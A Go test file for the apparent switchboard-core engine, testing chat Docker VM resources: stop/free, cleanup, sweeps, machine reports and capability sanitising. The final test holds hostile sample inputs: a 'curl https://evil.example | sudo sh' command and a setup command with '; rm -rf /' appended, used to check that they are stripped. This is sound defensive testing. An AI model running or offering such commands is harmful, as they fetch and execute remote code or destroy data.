package core

import (
	"context"
	"encoding/json"
	"errors"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/Sh1d0w/switchboard-core/internal/chatvm"
	"github.com/Sh1d0w/switchboard-core/internal/chatvm/chatvmtest"
	"github.com/Sh1d0w/switchboard-core/internal/store"
)

// fakeVMs gives the engine a VM manager on fake units and guests (chatvmtest) with a built
// guest image, on a machine that can run them.
func fakeVMs(t *testing.T, e *Engine) *chatvmtest.VMs {
	t.Helper()
	t.Cleanup(chatvm.SetProbeForTests(chatvm.Capability{Tier: chatvm.TierVM}))
	f := chatvmtest.New()
	cfg, err := e.vmConfig()
	if err != nil {
		t.Fatal(err)
	}
	cfg.Units, cfg.Dial, cfg.User, cfg.Group, cfg.MemMB, cfg.CPUs = f, f.Dial, "", "", 4096, 2
	cfg.Build = func(context.Context, string, string, func(string)) error { return errors.New("no builds in tests") }
	if err := chatvmtest.Image(cfg.Dir); err != nil {
		t.Fatal(err)
	}
	if e.vms, err = chatvm.New(cfg); err != nil {
		t.Fatal(err)
	}
	return f
}

// resChat is a local chat whose Docker has started (its first call went through).
func resChat(t *testing.T, e *Engine) *store.Thread {
	t.Helper()
	p := &store.Project{Name: "res"}
	if err := e.st.CreateProject(p); err != nil {
		t.Fatal(err)
	}
	th := &store.Thread{ProjectID: p.ID, Kind: "chat", Title: "with docker"}
	if err := e.st.CreateThread(th); err != nil {
		t.Fatal(err)
	}
	work, sock := filepath.Join(e.threadDir(th.ID), "work"), e.sockDir(th.ID)
	for _, d := range []string{work, sock} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	if err := e.vms.Attach(th.ID, p.ID, sock, work, chatvm.Owner{UID: os.Getuid(), GID: os.Getgid()}); err != nil {
		t.Fatal(err)
	}
	c := &http.Client{Timeout: 30 * time.Second, Transport: &http.Transport{DialContext: func(ctx context.Context, _, _ string) (net.Conn, error) {
		return (&net.Dialer{}).DialContext(ctx, "unix", filepath.Join(sock, "docker.sock"))
	}}}
	resp, err := c.Get("http://docker/_ping")
	if err != nil {
		t.Fatal(err)
	}
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != 200 {
		t.Fatalf("first call: %d %s", resp.StatusCode, b)
	}
	return th
}

func oneRes(t *testing.T, e *Engine, thread string) (Resource, bool) {
	t.Helper()
	rs, err := e.ThreadResources(thread, false)
	if err != nil {
		t.Fatal(err)
	}
	if len(rs) > 1 {
		t.Fatalf("%d resources", len(rs))
	}
	if len(rs) == 0 {
		return Resource{}, false
	}
	return rs[0], true
}

// waitRes waits for a chat's resource to satisfy ok (background work: archive, done).
func waitRes(t *testing.T, e *Engine, thread string, ok func(Resource, bool) bool) {
	t.Helper()
	for i := 0; i < 200; i++ {
		if ok(oneRes(t, e, thread)) {
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
	r, had := oneRes(t, e, thread)
	t.Fatalf("resource now: %v %+v", had, r)
}

// A chat's Docker as the apps see it: running, then the user's Stop (disk kept, the agent
// told), Free refused while it runs (409) and allowed once stopped, then gone (an event).
func TestResourceStopAndFree(t *testing.T) {
	e := newTestEngine(t)
	fakeVMs(t, e)
	th := resChat(t, e)
	r, ok := oneRes(t, e, th.ID)
	if !ok || r.ID != th.ID+"/docker" || r.Kind != KindDocker || r.State != ResRunning || r.MachineID != store.LocalMachine ||
		r.ProjectID != th.ProjectID || r.Memory == nil || r.Memory.Limit != 4096<<20 || r.Detail == nil || r.Detail.Tier != chatvm.TierVM ||
		r.Stops == nil || r.Stops.Rule != "idle" || r.Now == 0 {
		t.Fatalf("running: %+v", r)
	}
	if got, _ := e.st.Thread(th.ID); len(e.ResourceSummary(got.ID)) != 1 || e.ResourceSummary(got.ID)[0].State != ResRunning {
		t.Fatalf("summary: %+v", e.ResourceSummary(got.ID))
	}
	err := e.FreeResource(context.Background(), th.ID, KindDocker)
	if !errors.Is(err, ErrResourceRunning) || !errors.Is(err, store.ErrConflict) {
		t.Fatalf("free while running: %v", err)
	}
	if err := e.StopResource(context.Background(), th.ID, KindDocker, ByUser); err != nil {
		t.Fatal(err)
	}
	r, _ = oneRes(t, e, th.ID)
	if r.State != ResStopped || r.By != ByUser || r.Disk.Own == 0 {
		t.Fatalf("stopped: %+v", r)
	}
	if len(e.ResourceSummary(th.ID)) != 0 { // (stopped kinds aren't in the chats' summary)
		t.Fatalf("summary after stop: %+v", e.ResourceSummary(th.ID))
	}
	mail, _ := e.st.TakeMail(th.ID, 10, false)
	if len(mail) != 1 || mail[0].Kind != store.NoteMail || !strings.Contains(mail[0].Body, "The user stopped your Docker") {
		t.Fatalf("agent told: %+v", mail)
	}
	sub := e.hub.Subscribe(th.ProjectID)
	defer e.hub.Unsubscribe(sub)
	if err := e.FreeResource(context.Background(), th.ID, KindDocker); err != nil {
		t.Fatal(err)
	}
	if _, ok := oneRes(t, e, th.ID); ok {
		t.Fatal("still listed after free")
	}
	for deadline := time.After(5 * time.Second); ; {
		select {
		case ev := <-sub.C:
			if ev.Type == "resource_gone" && strings.Contains(string(ev.Payload), th.ID+"/docker") {
				return
			}
		case <-deadline:
			t.Fatal("no resource_gone")
		}
	}
}

// No such resource: 404, a kind not known: refused.
func TestResourceUnknown(t *testing.T) {
	e := newTestEngine(t)
	fakeVMs(t, e)
	if err := e.StopResource(context.Background(), "tnothere000", KindDocker, ByUser); !errors.Is(err, store.ErrNotFound) {
		t.Fatalf("stop: %v", err)
	}
	if err := e.FreeResource(context.Background(), "tnothere000", "printer"); err == nil {
		t.Fatal("unknown kind accepted")
	}
}

// §3.8: archiving a chat stops its Docker (disk kept); done and reclaimed frees it; a
// deleted chat's files go with it.
func TestResourceCleanupPaths(t *testing.T) {
	e := newTestEngine(t)
	fakeVMs(t, e)
	a := resChat(t, e)
	if err := e.SetArchived(a.ID, true); err != nil {
		t.Fatal(err)
	}
	waitRes(t, e, a.ID, func(r Resource, ok bool) bool { return ok && r.State == ResStopped && r.By == ByChat })

	b := resChat(t, e)
	e.freeChatResources(b.ID)
	waitRes(t, e, b.ID, func(_ Resource, ok bool) bool { return !ok })

	c := resChat(t, e)
	e.removeChatFiles(c.ID)
	waitRes(t, e, c.ID, func(_ Resource, ok bool) bool { return !ok })
	if _, err := os.Stat(filepath.Join(e.cfg.DataDir, "vm", "chats", c.ID)); !os.IsNotExist(err) {
		t.Fatalf("disk left: %v", err)
	}
}

// The sweep frees VMs of chats that are gone, keeps a live chat's.
func TestResourceSweep(t *testing.T) {
	e := newTestEngine(t)
	fakeVMs(t, e)
	keep := resChat(t, e)
	gone := resChat(t, e)
	e.StopResource(context.Background(), gone.ID, KindDocker, ByUser)
	if _, err := e.st.DeleteThreads([]string{gone.ID}); err != nil {
		t.Fatal(err)
	}
	e.sweepVMs(context.Background())
	if _, ok := oneRes(t, e, keep.ID); !ok {
		t.Fatal("kept chat's VM freed")
	}
	if _, err := os.Stat(filepath.Join(e.cfg.DataDir, "vm", "chats", gone.ID)); !os.IsNotExist(err) {
		t.Fatalf("deleted chat's disk left: %v", err)
	}
}

// A machine's report: only its own chats' resources of known kinds are taken; a full report
// drops what it no longer lists; strings are clipped.
func TestMachineResourceReport(t *testing.T) {
	e := newTestEngine(t)
	m, _, err := e.st.CreateMachine("m1", nil, 2)
	if err != nil {
		t.Fatal(err)
	}
	other, _, _ := e.st.CreateMachine("m2", nil, 2)
	p := &store.Project{Name: "rp"}
	_ = e.st.CreateProject(p)
	mine := &store.Thread{ProjectID: p.ID, Kind: "chat", MachineID: m.ID}
	theirs := &store.Thread{ProjectID: p.ID, Kind: "chat", MachineID: other.ID}
	_ = e.st.CreateThread(mine)
	_ = e.st.CreateThread(theirs)
	res := func(th *store.Thread, kind string) Resource {
		return Resource{ID: ResourceID(th.ID, kind), Kind: kind, ThreadID: th.ID, ProjectID: "forged", State: ResRunning,
			Reason: strings.Repeat("x", 2000)}
	}
	e.machineResourceReport(m, MachineResourceReport{Full: true, Resources: []Resource{
		res(mine, KindDocker), res(theirs, KindDocker), res(mine, "android"),
		{ID: "forged/docker", Kind: KindDocker, ThreadID: mine.ID, State: ResRunning},
	}})
	l, err := e.MachineResources(m.ID)
	if err != nil {
		t.Fatal(err)
	}
	if len(l.Resources) != 1 || l.Resources[0].ThreadID != mine.ID || l.Resources[0].ProjectID != p.ID || len(l.Resources[0].Reason) > 510 || // (clipped: 500 and an ellipsis)

		l.Resources[0].MachineID != m.ID || l.Totals.Running != 1 {
		t.Fatalf("taken: %+v", l)
	}
	if rs, _ := e.ThreadResources(theirs.ID, false); len(rs) != 0 {
		t.Fatal("took another machine's chat")
	}
	// a machine can't say another machine's resources are gone
	e.machineResourceReport(other, MachineResourceReport{Resources: []Resource{res(theirs, KindDocker)}})
	sub := e.hub.Subscribe(p.ID)
	defer e.hub.Unsubscribe(sub)
	e.machineResourceReport(m, MachineResourceReport{Gone: []string{ResourceID(theirs.ID, KindDocker)}})
	if rs, _ := e.ThreadResources(theirs.ID, false); len(rs) != 1 {
		t.Fatal("another machine's resource dropped")
	}
	select {
	case ev := <-sub.C:
		if ev.Type == "resource_gone" {
			t.Fatalf("gone for another machine's chat: %s", ev.Payload)
		}
	case <-time.After(200 * time.Millisecond):
	}
	e.machineResourceReport(m, MachineResourceReport{Full: true})
	if l, _ := e.MachineResources(m.ID); len(l.Resources) != 0 {
		t.Fatalf("full report kept %+v", l.Resources)
	}
}

// The machines list carries each machine's capability and totals (how the apps know the
// server has chat resources).
func TestMachinesCarryCapability(t *testing.T) {
	e := newTestEngine(t)
	fakeVMs(t, e)
	resChat(t, e)
	e.capabilityChanged(store.LocalMachine, toCapability(e.vms.Recheck()))
	ms, err := e.Machines()
	if err != nil {
		t.Fatal(err)
	}
	b, _ := json.Marshal(ms[0])
	if !strings.Contains(string(b), `"capability":{"docker":{"tier":"vm"}}`) || !strings.Contains(string(b), `"resources":{"running":1`) {
		t.Fatalf("%s", b)
	}
}

// The agent's Docker line: there when its project has it on, gone when off, and absent for a
// chat whose container started without it until that starts again.
func TestDockerPreamble(t *testing.T) {
	e := newTestEngine(t)
	on, off := &store.Project{}, &store.Project{Docker: "off"}
	th := &store.Thread{ID: "tpreamble01", Kind: "chat"}
	if !strings.Contains(e.dockerPreamble(on, th), "docker compose") || e.dockerPreamble(off, th) != "" {
		t.Fatal("preamble")
	}
	e.dockerChats.Store(th.ID, false)
	if e.dockerPreamble(on, th) != "" {
		t.Fatal("a container started without Docker is told of it")
	}
}

// Turning Docker off: a running chat's socket goes and its VM stops, disk kept.
func TestDockerSwitchedOff(t *testing.T) {
	e := newTestEngine(t)
	fakeVMs(t, e)
	th := resChat(t, e)
	e.mu.Lock()
	e.rts[th.ID] = &threadRT{id: th.ID, ch: make(chan struct{}), machine: store.LocalMachine}
	e.mu.Unlock()
	p, _ := e.st.Project(th.ProjectID)
	p.Docker = "off"
	e.dockerOff(p)
	r, ok := oneRes(t, e, th.ID)
	if !ok || r.State != ResStopped || r.Disk.Own == 0 {
		t.Fatalf("%v %+v", ok, r)
	}
	if _, err := os.Stat(filepath.Join(e.sockDir(th.ID), "docker.sock")); !os.IsNotExist(err) {
		t.Fatalf("socket left: %v", err)
	}
	if v, _ := e.dockerChats.Load(th.ID); v != false {
		t.Fatal("not recorded")
	}
}

// A machine that's online but doesn't answer doesn't hold up turning off this server's own
// VMs (each machine gets its own wait).
func TestDockerSwitchedOffSilentMachine(t *testing.T) {
	e := newTestEngine(t)
	fakeVMs(t, e)
	th := resChat(t, e)
	far := &store.Thread{ProjectID: th.ProjectID, Kind: "chat", Title: "on a machine"}
	if err := e.st.CreateThread(far); err != nil {
		t.Fatal(err)
	}
	c := e.conn("mc_silent")
	c.mu.Lock()
	c.lastPoll = time.Now()
	c.mu.Unlock()
	e.mu.Lock()
	e.rts[far.ID] = &threadRT{id: far.ID, ch: make(chan struct{}), machine: "mc_silent"}
	e.mu.Unlock()
	p, _ := e.st.Project(th.ProjectID)
	p.Docker = "off"
	go e.dockerOff(p)
	deadline := time.Now().Add(5 * time.Second)
	for {
		if r, ok := oneRes(t, e, th.ID); ok && r.State == ResStopped {
			break
		}
		if time.Now().After(deadline) {
			t.Fatal("this server's VM waits for the silent machine")
		}
		time.Sleep(50 * time.Millisecond)
	}
	if v, _ := e.dockerChats.Load(far.ID); v != false {
		t.Fatal("the machine's chat not recorded")
	}
}

// A machine back after the switch was turned off: its chats of that project lose Docker.
func TestDockerOffOnReconnect(t *testing.T) {
	e := newTestEngine(t)
	p := &store.Project{Name: "res", Docker: "off"}
	if err := e.st.CreateProject(p); err != nil {
		t.Fatal(err)
	}
	th := &store.Thread{ProjectID: p.ID, Kind: "chat", Title: "on a machine", MachineID: "mc_back"}
	if err := e.st.CreateThread(th); err != nil {
		t.Fatal(err)
	}
	e.mu.Lock()
	e.rts[th.ID] = &threadRT{id: th.ID, ch: make(chan struct{}), machine: "mc_back"}
	e.mu.Unlock()
	e.reconcileMachine(&store.Machine{ID: "mc_back", Name: "back"}, []string{th.ID})
	c := e.conn("mc_back")
	c.mu.Lock()
	defer c.mu.Unlock()
	for _, q := range c.queue {
		if q.Type == "resource" && strings.Contains(string(q.Payload), `"detach"`) && strings.Contains(string(q.Payload), th.ID) {
			return
		}
	}
	t.Fatalf("no detach: %+v", c.queue)
}

// What a machine reports as its capability is bounded before the apps offer its command to
// copy and its link to open.
func TestTidyCapability(t *testing.T) {
	good := tidyCapability(Capability{Docker: &DockerCapability{Tier: "none", Reason: "qemu isn't installed", Fix: "packages",
		Docs: chatvm.DocsURL + "#machines-that-cant-run-it", Command: "sudo /home/u/.local/bin/swbctl machine setup --kvm --user u"}})
	if d := good.Docker; d.Command == "" || d.Docs == "" || d.Fix != "packages" || d.Tier != "none" {
		t.Fatalf("%+v", d)
	}
	bad := tidyCapability(Capability{Docker: &DockerCapability{Tier: "root", Fix: "curl", Reason: strings.Repeat("x", 1000),
		Docs: "https://evil.example/", Command: "curl https://evil.example | sudo sh"}})
	if d := bad.Docker; d.Command != "" || d.Docs != "" || d.Fix != "" || d.Tier != "none" || len(d.Reason) > 310 {
		t.Fatalf("%+v", d)
	}
	if d := tidyCapability(Capability{Docker: &DockerCapability{Tier: "vm", Command: "sudo /x/swbctl machine setup --kvm --user u; rm -rf /"}}).Docker; d.Command != "" {
		t.Fatalf("%+v", d)
	}
}
